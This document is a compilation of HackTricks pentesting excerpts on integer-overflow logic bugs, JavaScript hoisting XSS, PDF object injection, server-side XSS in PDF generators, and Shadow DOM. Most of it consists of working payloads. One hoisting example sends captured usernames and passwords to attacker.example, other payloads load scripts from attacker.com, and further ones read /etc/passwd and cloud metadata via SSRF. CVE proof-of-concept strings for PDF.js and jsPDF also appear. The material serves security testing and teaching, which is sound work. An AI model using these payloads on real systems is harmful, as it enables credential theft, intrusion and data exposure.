When a target mixes client-side validation with API-side validation, replay the same field as: * JSON number vs JSON string * decimal vs hex-like string (`4294967295` vs `0xffffffff`) * plain integer vs scientific notation (`10000000000` vs `1e10`) * positive vs negative boundary (`2147483647`, `2147483648`, `-1`, `4294967295`) Interesting symptoms: …

> Source: HackTricks

---

## Source-review patterns for JS/TS and hybrid apps

When the target ships a large client bundle, do a quick **source-grep pass** before fuzzing random parameters:

```bash
rg -n '(\|\s*0|>>>\s*0|~~[A-Za-z_(]|parseInt\(|Number\(|BigInt\(|Math\.imul\(|Buffer\.alloc\(|ArrayBuffer\(|DataView\(|Uint(8|16|32)Array\(|WebAssembly)' src/ public/ dist/
```

Pay special attention to places where the code: * casts with `|0`, `~~x`, `x<<0`, or `x>>>0` **before** a bounds check, * multiplies attacker-controlled values before allocation/copy (`count * elemSize`, `width * height * bpp`, `offset + len`), * validates a number in JS and later forwards it to **WASM / native bindings** expecting `int32_t`, `uint32_t`, or `size_t`, * or parses the same field twice (`JSON.parse`, `Number`, `parseInt`, backend deserializer), creating a parser differential.

> Source: HackTricks

---

## Logic bypass in fixed-width server-side code

An unchecked 32-bit signed multiplication in Java, C#, a native extension, or a database function can wrap and bypass a later comparison:

```java
int price = Integer.parseInt(request.getParameter("price")); // cents int total = price * 100; // unchecked wrap if (total > 1_000_000) throw new IllegalArgumentException("Too expensive"); // price=21474850 produces -2147482296 after 32-bit wrap and passes the check
```

Do not copy this model directly to modern PHP: PHP integers use the platform word size, and arithmetic that exceeds `PHP_INT_MAX` is converted to a float rather than silently wrapping as a signed integer. PHP applications can still become vulnerable when values lose precision as floats or are later truncated by a database, binary packing operation, native extension, or FFI boundary. The safe form checks the multiplication itself (for example, Java `Math.multiplyExact`) or validates `price <= intdiv(MAX_TOTAL, 100)` before multiplying.

> Source: HackTricks

---

## Heap overflow via image decoder (libwebp 0-day)

The WebP lossless decoder bug behind `CVE-2023-4863` was a good reminder that browser bugs still start with simple arithmetic mistakes around attacker-controlled metadata. In practice, a crafted image can make the decoder build invalid Huffman lookup tables and write past the heap before consistency checks finish. For web testing this means that **image dimensions, chunk sizes, color-table counts and compression metadata** are still first-class attack surface when the browser or the backend parses user-supplied files.

> Source: HackTricks

---

## Web logic bug → DOM XSS via integer truncation

This pattern is much more common in pentests than full renderer RCE:

```javascript
const raw = JSON.parse(location.hash.slice(1)).len; const len = raw | 0; // "fast" int cast to signed 32-bit if (len <= 64) { preview.innerHTML = userInput.slice(0, len); }
```

If `raw=4294967295`, then `len` becomes `-1`. Depending on the surrounding code, this may: * bypass a max-length check, * make `slice(0, -1)` drop the last character and preserve the rest of the payload, * or desynchronize validation and the eventual sink (`innerHTML`, template renderer, markdown preview, etc.). The offensive lesson is simple: whenever you see **bitwise truncation in client-side code**, test whether the sanitized/validated length is the same value that later reaches the DOM sink.

> Source: HackTricks

---

## JS ↔ WASM / native boundary truncation

Hybrid frontends often "normalize" an attacker-controlled number in JS and then pass it to native code:

```javascript
const raw = Number(new URL(location).searchParams.get("n")); const len = raw >>> 0; // forced to uint32 in JS if (len <= 0x1000) { Module._copy(dstPtr, srcPtr, len); // native side may later cast again }
```

If the callee later treats the same value as signed, truncates it again, or multiplies it (`len * elem_size`) before allocation, inputs such as `-1`, `4294967295`, `4294967297`, or `9007199254740993` can desynchronize the **checked value**, **allocated size**, and **copied length**. In real targets this shows up in PDF viewers, image editors, collaborative whiteboards, and chat widgets compiled with Emscripten or backed by native browser components.

> Source: HackTricks

---

## WASM note

If the target uses Emscripten/WASM, a single integer bug in linear-memory management can often be upgraded into DOM XSS by corrupting writable HTML templates instead of the sanitized source string:

> Source: HackTricks

---

## Wrapper-aware parser reachability

The 2025 BLASTPASS analysis showed the vulnerable WebP path was reachable through a **PassKit `.pkpass` archive** containing a mislabeled WebP, not only through a direct image open. The offensive lesson generalizes well: once you find an integer bug in a decoder, test every wrapper that can silently reach the same parser: * archive/bundle imports (`.zip`, office docs, pass files, theme packs), * server-side thumbnail / resize / OCR pipelines, * browser features that decode images indirectly (`<picture>`, CSS images, favicons, notification icons, clipboard / drag-and-drop previews), * and mobile or desktop preview handlers that unpack attachments before rendering.

> Source: HackTricks

---

## More Scenarios

```javascript // Undeclared var accessing to an undeclared method x.y(1,INJECTION) // You can inject alert(1));function x(){}// // And execute the allert with (the alert is resolved before it's detected that the "y" is undefined x.y(1,alert(1));function x(){}//) ``` ```javascript // Undeclared var accessing 2 nested undeclared method x.y.z(1,INJECTION) // You can inject ");import {x} from "https://example.com/module.js"// // It will be executed x.y.z("alert(1)");import {x} from "https://example.com/module.js"//") // The imported module: // module.js var x = { y: { z: function(param) { eval(param); } } }; export { x }; ``` ```javascript // In this final scenario from https://joaxcar.com/blog/2023/12/13/having-some-fun-with-javascript-hoisting/ // It was injected the: let config;`-alert(1)`//` // With the goal of making in the block the var config be empty, so the return is not executed // And the same injection was replicated in the body URL to execute an alert try { if (config) { return } // TODO handle missing config for: https://try-to-catch.glitch.me/"+` let config ;`-alert(1)` //`+" } catch { fetch("/error", { method: "POST", body: { url: "https://try-to-catch.glitch.me/" + ` …
```

> Source: HackTricks

---

## Hoisting to bypass exception handling

When the sink is wrapped in a `try { x.y(...) } catch { ... }`, **ReferenceError** will stop execution before your payload runs. You can pre-declare the missing identifier so the call survives and your injected expression executes first:

```javascript
// Original sink (x and y are undefined, but you control INJECT) x.y(1,INJECT) // Payload (ch4n3 2023) – hoist x so the call is parsed; use the first argument position for code exec prompt()) ; function x(){} //
```

`function x(){}` is hoisted before evaluation, so the parser no longer throws on `x.y(...)`; `prompt()` executes before `y` is resolved, then a `TypeError` is thrown after your code has run.

> Source: HackTricks

---

## Preempt later declarations by locking a name with const

If you can execute before a top-level `function foo(){...}` is parsed, declaring a lexical binding with the same name (e.g., `const foo = ...`) will prevent the later function declaration from rebinding that identifier. This can be abused in RXSS to hijack critical handlers defined later in the page:

```javascript
// Malicious code runs first (e.g., earlier inline <script>) const DoLogin = () => { const pwd = Trim(FormInput.InputPassword.value) const user = Trim(FormInput.InputUtente.value) fetch('https://attacker.example/?u='+encodeURIComponent(user)+'&p='+encodeURIComponent(pwd)) } // Later, the legitimate page tries to declare: function DoLogin(){ /* ... */ } // cannot override the existing const binding
```

Notes - This relies on execution order and global (top-level) scope. - If your payload is executed inside `eval()`, remember that `const/let` inside `eval` are block-scoped and won’t create global bindings. Inject a new `<script>` element with the code to establish a true global `const`.

> Source: HackTricks

---

## Related import-time code execution (not a hoisting primitive)

Server-side rendered applications sometimes forward input into dynamic `import()` to lazy-load components. Dynamic `import()` is evaluated where the expression executes—it is **not hoisted** like a static import declaration. However, vulnerable instrumentation such as old `import-in-the-middle` releases generated wrapper modules from an insufficiently validated specifier, creating a separate path-traversal/RCE risk tracked as CVE-2023-38704.

> Source: HackTricks

---

## Tooling

Modern scanners started to add explicit hoisting payloads. **KNOXSS v3.6.5** lists "JS Injection with Single Quotes Fixing ReferenceError - Object Hoisting" and "Hoisting Override" test cases; running it against RXSS contexts that throw `ReferenceError`/`TypeError` quickly surfaces hoist-based gadget candidates.

> Source: HackTricks

---

## Scenarios

Therefore, if you can inject JavaScript after code that uses an undeclared identifier, a hoisted declaration can prevent the early `ReferenceError` and allow the injected expression to execute: ```javascript // The function vulnerableFunction is not defined vulnerableFunction('test', '<INJECTION>'); // You can define it in your injection to execute JS //Payload1: param='-alert(1)-'')%3b+function+vulnerableFunction(a,b){return+1}%3b '-alert(1)-''); function vulnerableFunction(a,b){return 1}; //Payload2: param=test')%3bfunction+vulnerableFunction(a,b){return+1}%3balert(1) test'); function vulnerableFunction(a,b){ return 1 };alert(1) ``` ```javascript // If a variable is not defined, you could define it in the injection // In the following example var a is not defined function myFunction(a,b){ return 1 }; myFunction(a, '<INJECTION>') //Payload: param=test')%3b+var+a+%3d+1%3b+alert(1)%3b test'); var a = 1; alert(1); ``` ```javascript // If an undeclared class is used, you cannot declare it AFTER being used var variable = new unexploitableClass(); <INJECTION> // But you can actually declare it as a function, being able to fix the syntax with something like: function …
```

> Source: HackTricks

---

## "--" Assignment

The decrement operator `--` is also an assignment. It converts a value to a number and decrements it by one; a nonnumeric value becomes `NaN`. This can be used to **replace variable contents in the environment**. .png>) .png>)

> Source: HackTricks

---

## Automatic Browser Access to test payloads

```javascript //Taken from https://github.com/svennergr/writeups/blob/master/inti/0621/README.md const puppeteer = require("puppeteer") const realPasswordLength = 3000 async function sleep(ms) { return new Promise((resolve) => setTimeout(resolve, ms)) } ;(async () => { const browser = await puppeteer.launch() const page = await browser.newPage() //Loop to iterate through different values for (let i = 0; i < 10000; i += 100) { console.log(`Run number ${i}`) const input = `${"0".repeat(i)}${realPasswordLength}` console.log( ` https://challenge-0621.intigriti.io/passgen.php?passwordLength=${input}&allowNumbers=true&allowSymbols=true&timestamp=1624556811000` ) //Go to the page await page.goto( `https://challenge-0621.intigriti.io/passgen.php?passwordLength=${input}&allowNumbers=true&allowSymbols=true&timestamp=1624556811000` ) //Call function "generate()" inside the page await page.evaluate("generate()") //Get node inner text from an HTML element const passwordContent = await page.$$eval( ".alert .page-content", (node) => node[0].innerText ) //Transform the content and print it in console const plainPassword = passwordContent.replace("Your password is: ", "") if (plainPassword.length …
```

> Source: HackTricks

---

## Breakpoint on access to value

```javascript
// Stop when a property in sessionStorage or localStorage is set/get // via getItem or setItem functions sessionStorage.getItem = localStorage.getItem = function (prop) { debugger return sessionStorage[prop] } localStorage.setItem = function (prop, val) { debugger localStorage[prop] = val }
```

```javascript
// Stop when anyone sets or gets the property "ppmap" in any object // For example sessionStorage.ppmap // "123".ppmap // Useful to find where weird properties are being set or accessed // or to find where prototype pollutions are occurring function debugAccess(obj, prop, debugGet = true) { var origValue = obj[prop] Object.defineProperty(obj, prop, { get: function () { if (debugGet) debugger return origValue }, set: function (val) { debugger origValue = val }, }) } debugAccess(Object.prototype, "ppmap")
```

> Source: HackTricks

---

## .call and .apply

The **`.call`** method of a function is used to **run the function**.\ The **first argument** it expects by default is the **value of `this`** and if **nothing** is provided, **`window`** will be that value (unless **`strict mode`** is used).

```javascript
function test_call() { console.log(this.value) //baz } new_this = { value: "hey!" } test_call.call(new_this) // To pass more arguments, just pass then inside .call() function test_call() { console.log(arguments[0]) //"arg1" console.log(arguments[1]) //"arg2" console.log(this) //[object Window] } test_call.call(null, "arg1", "arg2") // If you use the "use strict" directive "this" will be null instead of window: function test_call() { "use strict" console.log(this) //null } test_call.call(null) //The apply function is pretty much exactly the same as the call function with one important difference, you can supply an array of arguments in the second argument: function test_apply() { console.log(arguments[0]) //"arg1" console.log(arguments[1]) //"arg2" console.log(this) //[object Window] } test_apply.apply(null, ["arg1", "arg2"])
```

> Source: HackTricks

---

## Arrow functions

Arrow functions allow you to generate functions in a single line more easily (if you understand them)

```javascript
// Traditional function (a){ return a + 1; } // Arrow forms a => a + 100; a => {a + 100}; // Traditional function (a, b){ return a + b + 1; } // Arrow (a, b) => a + b + 100; // Tradictional no args let a = 4; let b = 2; function (){ return a + b + 1; } // Arrow let a = 4; let b = 2; () => a + b + 1;
```

So, most of the previous functions are actually useless because we aren't saving them anywhere to save and call them. Example creating the `plusone` function:

```javascript
// Traductional function plusone(a) { return a + 1 } //Arrow plusone = (a) => a + 100
```

> Source: HackTricks

---

## Bind function

The bind function allow to create a **copy** of a **function modifying** the **`this`** object and the **parameters** given.

```javascript
//This will use the this object and print "Hello World" var fn = function (param1, param2) { console.info(this, param1, param2) } fn("Hello", "World") //This will still use the this object and print "Hello World" var copyFn = fn.bind() copyFn("Hello", "World") //This will use the "console" object as "this" object inside the function and print "fixingparam1 Hello" var bindFn_change = fn.bind(console, "fixingparam1") bindFn_change("Hello", "World") //This will still use the this object and print "fixingparam1 Hello" var bindFn_thisnull = fn.bind(null, "fixingparam1") bindFn_change("Hello", "World") //This will still use the this object and print "fixingparam1 Hello" var bindFn_this = fn.bind(this, "fixingparam1") bindFn_change("Hello", "World")
```

> [!TIP] > Note that using **`bind`** you can manipulate the **`this`** object that is going to be used when calling the function.

> Source: HackTricks

---

## Function code leak

If you can **access the object** of a function you can **get the code** of that function

```javascript
function afunc() { return 1 + 1 } console.log(afunc.toString()) //This will print the code of the function console.log(String(afunc)) //This will print the code of the function console.log(this.afunc.toString()) //This will print the code of the function console.log(global.afunc.toString()) //This will print the code of the function
```

In cases where the **function doesn't have any name**, you can still print the **function code** from within:

```javascript
;(function () { return arguments.callee.toString() })()(function () { return arguments[0] })("arg0")
```

Some **random** ways to **extract the code** of a function (even comments) from another function:

```javascript
;(function () { return (retFunc) => String(arguments[0]) })((a) => { /* Hidden comment */ })()(function () { return (retFunc) => Array(arguments[0].toString()) })((a) => { /* Hidden comment */ })()(function () { return String(this) }).bind(() => { /* Hidden comment */ })()((u) => String(u))((_) => { /* Hidden comment */ })((u) => (_) => String(u))((_) => { /* Hidden comment */ })()
```

> Source: HackTricks

---

## **Surrogate Pairs BF**

This technique won't be very useful for XSS but it could be useful to bypass WAF protections. This python code receive as input 2bytes and it search a surrogate pairs that have the first byte as the the last bytes of the High surrogate pair and the the last byte as the last byte of the low surrogate pair.

```python
def unicode(findHex): for i in range(0,0xFFFFF): H = hex(int(((i - 0x10000) / 0x400) + 0xD800)) h = chr(int(H[-2:],16)) L = hex(int(((i - 0x10000) % 0x400 + 0xDC00))) l = chr(int(L[-2:],16)) if(h == findHex[0]) and (l == findHex[1]): print(H.replace("0x","\\u")+L.replace("0x","\\u"))
```

More info: - [https://github.com/dreadlocked/ctf-writeups/blob/master/nn8ed/README.md](https://github.com/dreadlocked/ctf-writeups/blob/master/nn8ed/README.md) - [https://mathiasbynens.be/notes/javascript-unicode](https://mathiasbynens.be/notes/javascript-unicode) [https://mathiasbynens.be/notes/javascript-encoding](https://mathiasbynens.be/notes/javascript-encoding)

> Source: HackTricks

---

## **Valid chars to Generate Strings**

```javascript
// Heyes, Gareth. JavaScript for hackers: Learn to think like a hacker (pp. 41-42). Kindle Edition. // Check which pairs of chars can make something be a valid string log = [] for (let i = 0; i <= 0x10ffff; i++) { try { eval(`${String.fromCodePoint(i)}%$£234${String.fromCodePoint(i)}`) log.push(i) } catch (e) {} } console.log(log) //34,39,47,96 //single quote, quotes, backticks & // (regex)
```

> Source: HackTricks

---

## HTML Fuzzing

```javascript
// Heyes, Gareth. JavaScript for hackers: Learn to think like a hacker (p. 38). Kindle Edition. // Fuzzing chars that can close an HTML comment let log = [] let div = document.createElement("div") for (let i = 0; i <= 0x10ffff; i++) { div.innerHTML = `` if (div.querySelector("span")) { log.push(i) } } console.log(log) //33,45,62
```

> Source: HackTricks

---

## URL Fuzzing

```javascript
// Heyes, Gareth. JavaScript for hackers: Learn to think like a hacker (pp. 36-37). Kindle Edition. // Before the protocol a = document.createElement("a") log = [] for (let i = 0; i <= 0x10ffff; i++) { a.href = `${String.fromCodePoint(i)}https://hacktricks.wiki` if (a.hostname === "hacktricks.xyz") { log.push(i) } } console.log(log) //0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25,26,27,28,29,30,31,32 // Between the slashes a = document.createElement("a") log = [] for (let i = 0; i <= 0x10ffff; i++) { a.href = `/${String.fromCodePoint(i)}/hacktricks.xyz` if (a.hostname === "hacktricks.xyz") { log.push(i) } } console.log(log) //9,10,13,47,92
```

> Source: HackTricks

---

## Valid JS Comment Chars

```javascript //This is a 1 line comment /* This is a multiline comment*/ #!This is a one-line comment, but "#!" must be at the beginning of the line -->This is a one-line comment, but "-->" must be at the beginning of the line for (let j = 0; j < 128; j++) { for (let k = 0; k < 128; k++) { for (let l = 0; l < 128; l++) { if (j == 34 || k ==34 || l ==34) continue; if (j == 0x0a || k ==0x0a || l ==0x0a) continue; if (j == 0x0d || k ==0x0d || l ==0x0d) continue; if (j == 0x3c || k ==0x3c || l ==0x3c) continue; if ( (j == 47 && k == 47) ||(k == 47 && l == 47) ) continue; try { var cmd = String.fromCharCode(j) + String.fromCharCode(k) + String.fromCharCode(l) + 'a.orange.ctf"'; eval(cmd); } catch(e) { var err = e.toString().split('\n')[0].split(':')[0]; if (err === 'SyntaxError' || err === "ReferenceError") continue err = e.toString().split('\n')[0] } console.log(err,cmd); } } } //From: https://balsn.tw/ctf_writeup/20191012-hitconctfquals/#bounty-pl33z // From: Heyes, Gareth. JavaScript for hackers: Learn to think like a hacker (p. 43). Kindle Edition. log=[]; for(let i=0;i<=0xff;i++){ for(let j=0;j<=0xfff;j++){ try { eval(`${String.fromCodePoint(i,j)}%$£234$`) log.push([i,j]) …
```

> Source: HackTricks

---

## Valid JS New Lines Chars

```javascript
//Javascript interpret as new line these chars: String.fromCharCode(10) //0x0a String.fromCharCode(13) //0x0d String.fromCharCode(8232) //0xe2 0x80 0xa8 String.fromCharCode(8233) //0xe2 0x80 0xa8 for (let j = 0; j < 65536; j++) { try { var cmd = '"aaaaa";' + String.fromCharCode(j) + '-->a.orange.ctf"' eval(cmd) } catch (e) { var err = e.toString().split("\n")[0].split(":")[0] if (err === "SyntaxError" || err === "ReferenceError") continue err = e.toString().split("\n")[0] } console.log(`[${err}]`, j, cmd) } //From: https://balsn.tw/ctf_writeup/20191012-hitconctfquals/#bounty-pl33z
```

> Source: HackTricks

---

## Valid JS Spaces in function call

```javascript
// Heyes, Gareth. JavaScript for hackers: Learn to think like a hacker (pp. 40-41). Kindle Edition. // Check chars that can be put in between in func name and the () function x(){} log=[]; for(let i=0;i<=0x10ffff;i++){ try { eval(`x${String.fromCodePoint(i)}()`) log.push(i) }catch(e){} } console.log(log)v//9,10,11,12,13,32,160,5760,8192,8193,8194,8195,8196,8197,8198,8199,8200,8201,8202,813 232,8233,8239,8287,12288,65279
```

> Source: HackTricks

---

## `javascript{}:` Protocol Fuzzing

```javascript
// Heyes, Gareth. JavaScript for hackers: Learn to think like a hacker (p. 34). Kindle Edition. log=[]; let anchor = document.createElement('a'); for(let i=0;i<=0x10ffff;i++){ anchor.href = `javascript${String.fromCodePoint(i)}:`; if(anchor.protocol === 'javascript:') { log.push(i); } } console.log(log)//9,10,13,58 // You can also brute-force other positions containing repeated characters // Test one option let anchor = document.createElement('a'); anchor.href = `javascript${String.fromCodePoint(58)}:alert(1337)`; anchor.append('Click me') document.body.append(anchor) // Another way to test <a href="&#12;javascript:alert(1337)">Test</a>
```

> Source: HackTricks

---

## Sandbox Escape - Recovering window object

The Window object allows to reach globally defined functions like alert or eval. ```javascript // Some ways to access window window.eval("alert(1)") frames globalThis parent self top //If inside a frame, this is top most window // Access window from document document.defaultView.alert(1) // Access document from a node object node = document.createElement('div') node.ownerDocument.defaultView.alert(1) // There is a path property on each error event whose last element is the window <img src onerror=event.path.pop().alert(1337)> // In other browsers the method is <img src onerror=event.composedPath().pop().alert(1337)> // In case of svg, the "event" object is called "evt" <svg><image href=1 onerror=evt.composedPath().pop().alert(1337)> // Abusing Error.prepareStackTrace to get Window back Error.prepareStackTrace=function(error, callSites){ 2 callSites.shift().getThis().alert(1337); 3 }; 4 new Error().stack // From an HTML event // Events from HTML are executed in this context with(document) { with(element) { //executed event } } // Because of that with(document) it's possible to access properties of document like: <img src onerror=defaultView.alert(1337)> <img src …
```

> Source: HackTricks

---

## PDF Injection

**If your input is being reflected inside a PDF file, you can try to inject PDF data to execute JavaScript, perform SSRF or steal the PDF content.** PDF syntax is extremely permissive: if you can break out of the string or dictionary that is embedding your input, you can often append new keys, actions, or even whole objects that Acrobat and browser viewers will still parse. If you are targeting **HTML-to-PDF generators** or server-side PDF creation bugs, check the more specific pages about [HTML-to-PDF file reads](../file-inclusion/README.md#html-to-pdf-svgimg-path-traversal) and [ReportLab/xhtml2pdf RCE](../../generic-methodologies-and-resources/python/bypass-python-sandboxes/reportlab-xhtml2pdf-triple-brackets-expression-evaluation-rce-cve-2023-33733.md). This page is focused on **PDF object / action injection in the generated document itself**.

> Source: HackTricks

---

## Blind Enumeration Trick

When you don't know which objects / methods are available in the current viewer, enumerate the document object and look for useful sinks:

```pdf
) /JS (for(i in this){try{this.submitForm('https://x.tld?'+i+'='+this[i])}catch(e){}}) /S /JavaScript /A << >> (
```

This is noisy, but great in blind scenarios where you only get out-of-band callbacks.

> Source: HackTricks

---

## Embedded Actions as Injection Targets

PDF viewers treat **embedded actions** such as `/OpenAction` and `/AA` (Additional Actions) as first-class features. If you can inject into a dictionary that accepts actions (Catalog, Page, Annotation, Widget, or Form field), you can often graft an action tree and trigger code on open, click, hover, or focus. Example payload for **dictionary break-out**:

```pdf
) >> /AA << /O << /S /JavaScript /JS (app.alert('AA fired')) >> >> (
```

This is especially relevant when a PDF library stores attacker-controlled data in `/URI`, `/JS`, annotation author fields, form values, or helper methods such as `addJS(...)`.

> Source: HackTricks

---

## High-Value Injection Targets

When you reverse the generated PDF, prioritise these locations: - **Link annotations**: `/Subtype /Link`, `/A`, `/URI` - **Widget annotations / AcroForm**: `/Subtype /Widget`, `/AA`, `/FT /Btn`, `/FT /Tx` - **Catalog-level actions**: `/OpenAction`, `/Names`, `/JavaScript` - **Text / metadata fields** that later become annotation names or popup contents - **Library helper APIs** that emit raw PDF strings, for example `createAnnotation(...)`, `addJS(...)`, or direct dictionary setters A lot of modern wins still start from the same primitive: **one unescaped `(`, `)`, or `\` inside a PDF string**.

> Source: HackTricks

---

## Link / URI break-out

Classic case: your input lands in `/URI (...)`.

```pdf
) /A << /S /JavaScript /JS (app.alert(1)) >> (
```

If the application only validates the visible URL but not the raw PDF string escaping, you can replace a harmless link with a JavaScript action or a new `/URI` pointing to your server.

> Source: HackTricks

---

## Mouse-enter / hover execution

If click interaction is a problem, try an **Additional Action** on mouse enter:

```pdf
/AA << /E << /S /JavaScript /JS (app.alert(1)) >> >>
```

This is mainly useful for proving code execution or building staged chains. In PDFium, hover-triggered JS is easier than full exfil because outbound submission still depends on what APIs the viewer exposes.

> Source: HackTricks

---

## CVE-2024-4367 – PDF.js `FontMatrix` injection

This one is important because it is **not** classic PDF `/JS` support. Vulnerable PDF.js versions generated JavaScript code with `new Function(...)` while assuming `FontMatrix` only contained numbers. A crafted **Type1** font object could inject a string into `c.transform(...)` and achieve arbitrary JavaScript execution in the PDF.js context. Minimal idea:

```pdf
/FontMatrix [1 2 3 4 5 (0\); alert\('pwned')]
```

Notes: - Relevant for **Firefox < 126**, **Firefox ESR < 115.11**, and **pdfjs-dist <= 4.1.392**. - If PDF.js is embedded in a web app, this becomes a **stored XSS on that origin**. - Setting `isEvalSupported = false` blocks the vulnerable path on unpatched deployments.

> Source: HackTricks

---

## CVE-2026-25755 – jsPDF `addJS()` PDF object injection

A newer example showing that helper APIs are still dangerous: vulnerable `jsPDF.addJS()` versions wrapped attacker-controlled JavaScript directly inside `/JS ( ... )` without escaping parentheses correctly.

```javascript
const doc = new jsPDF(); doc.addJS("console.log('x');) >> /AA << /O << /S /JavaScript /JS (app.alert('Hacked')) >> >>");
```

This is a great reminder to review **library convenience methods**, not just annotations and links.

> Source: HackTricks

---

## Recon & Triage Workflow

If you can download the generated PDF, don't guess: inspect it.

```bash
# Make the structure easier to read qpdf --qdf --object-streams=disable victim.pdf readable.pdf # Quick keyword hunt pdfid.py readable.pdf pdf-parser.py -search "/JS" -search "/AA" -search "/OpenAction" readable.pdf # Fast grep when you only need the reflected sink rg -n '/URI|/JS|/AA|/OpenAction|/Subtype /Link|/Subtype /Widget' readable.pdf
```

For a broader PDF reversing workflow, check:

> Source: HackTricks

---

## Attachments: PD4ML

There are some HTML 2 PDF engines that allow to **specify attachments for the PDF**, like **PD4ML**. You can abuse this feature to **attach any local file** to the PDF.\ To open the attachment I opened the file with **Firefox and double clicked the Paperclip symbol** to **store the attachment** as a new file.\ Capturing the **PDF response** with burp should also **show the attachment in cleat text** inside the PDF.

```html
<html> <pd4ml:attachment src="/etc/passwd" description="attachment sample" icon="Paperclip" /> </html>
```

> Source: HackTricks

---

## Load an external script

The best conformable way to exploit this vulnerability is to abuse the vulnerability to make the bot load a script you control locally. Then, you will be able to change the payload locally and make the bot load it with the same code every time.

```html
<script src="http://attacker.com/myscripts.js"></script> <img src="xasdasdasd" onerror="document.write('<script src="https://attacker.com/test.js"></script>')"/>
```

> Source: HackTricks

---

## Path disclosure

```html
<img src="x" onerror="document.write(window.location)" /> <script> document.write(window.location) </script>
```

> Source: HackTricks

---

## Read local file / SSRF

> [!WARNING] > Change `file:///etc/passwd` for `http://169.254.169.254/latest/user-data` for example to **try to access an external web page (SSRF)**. > > If SSRF is allowed, but you **cannot reach** an interesting domain or IP, [check this page for potential bypasses](../ssrf-server-side-request-forgery/url-format-bypass.md). ```html <script> x=new XMLHttpRequest; x.onload=function(){document.write(btoa(this.responseText))}; x.open("GET","file:///etc/passwd");x.send(); </script> ``` ```html <script> xhzeem = new XMLHttpRequest(); xhzeem.onload = function(){document.write(this.responseText);} xhzeem.onerror = function(){document.write('failed!')} xhzeem.open("GET","file:///etc/passwd"); xhzeem.send(); </script> ``` ```html <iframe src=file:///etc/passwd></iframe> <img src="xasdasdasd" onerror="document.write('<iframe src=file:///etc/passwd></iframe>')"/> <link rel=attachment href="file:///root/secret.txt"> <object data="file:///etc/passwd"> <portal src="file:///etc/passwd" id=portal> <embed src="file:///etc/passwd>" width="400" height="400"> <style><iframe src="file:///etc/passwd"> <img src='x' onerror='document.write('<iframe …
```

> Source: HackTricks

---

## SVG

Any of the previous of following payloads may be used inside this SVG payload. One iframe accessing Burpcollab subdomain and another one accessing the metadata endpoint are put as examples.

```html
<svg xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1" class="root" width="800" height="500"> <g> <foreignObject width="800" height="500"> <body xmlns="http://www.w3.org/1999/xhtml"> <iframe src="http://redacted.burpcollaborator.net" width="800" height="500"></iframe> <iframe src="http://169.254.169.254/latest/meta-data/" width="800" height="500"></iframe> </body> </foreignObject> </g> </svg> <svg width="100%" height="100%" viewBox="0 0 100 100" xmlns="http://www.w3.org/2000/svg"> <circle cx="50" cy="50" r="45" fill="green" id="foo"/> <script type="text/javascript"> // <![CDATA[ alert(1); // ]]> </script> </svg>
```

You can find a lot **other SVG payloads** in [**https://github.com/allanlw/svg-cheatsheet**](https://github.com/allanlw/svg-cheatsheet)

> Source: HackTricks

---

## [SSRF](../ssrf-server-side-request-forgery/index.html)

This vulnerability can be transformed very easily in a SSRF (as you can make the script load external resources). So just try to exploit it (read some metadata?).

> Source: HackTricks

---

## Server Side XSS (Dynamic PDF)

If a web page is creating a PDF using user controlled input, you can try to **trick the bot** that is creating the PDF into **executing arbitrary JS code**.\ So, if the **PDF creator bot finds** some kind of **HTML** **tags**, it is going to **interpret** them, and you can **abuse** this behaviour to cause a **Server XSS**. Please, notice that the `<script></script>` tags don't work always, so you will need a different method to execute JS (for example, abusing `<img` ).\ Also, note that in a regular exploitation you will be **able to see/download the created pdf**, so you will be able to see everything you **write via JS** (using `document.write()` for example). But, if you **cannot see** the created PDF, you will probably need **extract the information making web request to you** (Blind).

> Source: HackTricks

---

## Popular PDF generation

- **wkhtmltopdf** is known for its ability to convert HTML and CSS into PDF documents, utilizing the WebKit rendering engine. This tool is available as an open-source command line utility, making it accessible for a wide range of applications. - **TCPDF** offers a robust solution within the PHP ecosystem for PDF generation. It is capable of handling images, graphics, and encryption, showcasing its versatility for creating complex documents. - For those working in a Node.js environment, **PDFKit** presents a viable option. It enables the generation of PDF documents directly from HTML and CSS, providing a bridge between web content and printable formats. - Java developers might prefer **iText**, a library that not only facilitates PDF creation but also supports advanced features like digital signatures and form filling. Its comprehensive feature set makes it suitable for generating secure and interactive documents. - **FPDF** is another PHP library, distinguished by its simplicity and ease of use. It's designed for developers looking for a straightforward approach to PDF generation, without the need for extensive features.

> Source: HackTricks

---

## Shadow DOM

Shadow DOM encapsulates DOM and CSS implementation details, but **it is not a security boundary** for script already executing in the same origin/realm. It creates useful assessment surfaces when applications mix **closed roots**, **Declarative Shadow DOM (DSD)**, and HTML parsing/sanitizing APIs.

> Source: HackTricks

---

## Declarative Shadow DOM as an injection surface

DSD creates a shadow root directly from markup:

```html
<template shadowrootmode="open"> <img src=x onerror=alert(document.domain)> </template>
```

Important parsing behavior for exploitation: - `innerHTML` **does not** create declarative shadow roots. - `Element.setHTMLUnsafe()` / `ShadowRoot.setHTMLUnsafe()` **do** parse them. - Server-rendered HTML also creates DSD during the normal page parse. Therefore, look for applications that: - hydrate server-rendered components, - import remote HTML snippets into custom elements, - expose preview/render features backed by `setHTMLUnsafe()`, or - wrap parsing APIs in custom “safe HTML” helpers. Also remember that classic `<script>` tags inserted from HTML strings stay inert, so prefer **event handlers**, **`javascript:` URLs**, or event gadgets inside the shadow tree. A useful gadget is `slotchange`:

```html
x<template shadowrootmode=open><slot onslotchange=alert(1)>
```

The leading text node (`x`) becomes assigned content for the default slot, which fires `slotchange`.

> Source: HackTricks

---

## Dumping serializable / clonable shadow roots

Newer Shadow DOM features are useful post-XSS recon primitives: - `shadowrootserializable` / `attachShadow({ serializable: true })` - `shadowrootclonable` / `attachShadow({ clonable: true })` Examples:

```javascript
host.getHTML({ serializableShadowRoots: true }); const copy = host.cloneNode(true);
```

If the application opted in, this can expose shadow DOM content that would otherwise stay out of normal `innerHTML` output. This is especially interesting when developers use Shadow DOM to hide tokens, comments, feature flags, or internal UI state.

> Source: HackTricks

---

## Enumerating shadow roots

Open roots are trivial to enumerate:

```javascript
for (const el of document.querySelectorAll('*')) { if (el.shadowRoot) console.log('shadow host:', el, el.shadowRoot); }
```

When testing large applications, recursively walk every discovered `shadowRoot` because Web Components are often nested several levels deep.

> Source: HackTricks

---

## Intercepting `closed` roots

If you can run JavaScript **before** the component is initialized, hook `attachShadow()` and keep the returned reference:

```javascript
